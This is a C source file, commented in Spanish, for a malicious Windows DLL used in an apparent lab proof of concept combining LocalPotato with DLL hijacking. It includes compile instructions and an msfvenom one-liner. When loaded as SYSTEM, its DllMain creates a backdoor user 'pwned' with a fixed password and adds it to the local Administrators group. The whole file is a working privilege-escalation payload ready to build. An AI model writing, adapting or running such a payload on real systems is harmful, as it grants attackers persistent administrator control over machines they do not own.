/* payload.c  —  DLL maliciosa para la PoC de LocalPotato + DLL Hijacking.
 *
 * Compilar en Kali (o cualquier host con mingw):
 *   x86_64-w64-mingw32-gcc payload.c -shared -o hijackme.dll
 *
 * Alternativa con msfvenom (sin escribir C):
 *   msfvenom -p windows/x64/exec CMD='net user pwned P@ssw0rd123! /add' -f dll -o hijackme.dll
 *
 * El payload se ejecuta al cargar la DLL (DLL_PROCESS_ATTACH), en el contexto del
 * servicio que la carga -> NT AUTHORITY\SYSTEM. La gracia del lab es que la DLL llega
 * a una carpeta protegida porque LocalPotato la ESCRIBE como SYSTEM (el usuario no podria).
 */
#include <windows.h>

void payload(void) {
    system("net user pwned P@ssw0rd123! /add");
    system("net localgroup Administradores pwned /add");  /* Windows en espanol */
    system("net localgroup Administrators  pwned /add");  /* Windows en ingles  */
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    switch (reason) {
        case DLL_PROCESS_ATTACH:
            payload();
            break;
    }
    return TRUE;
}
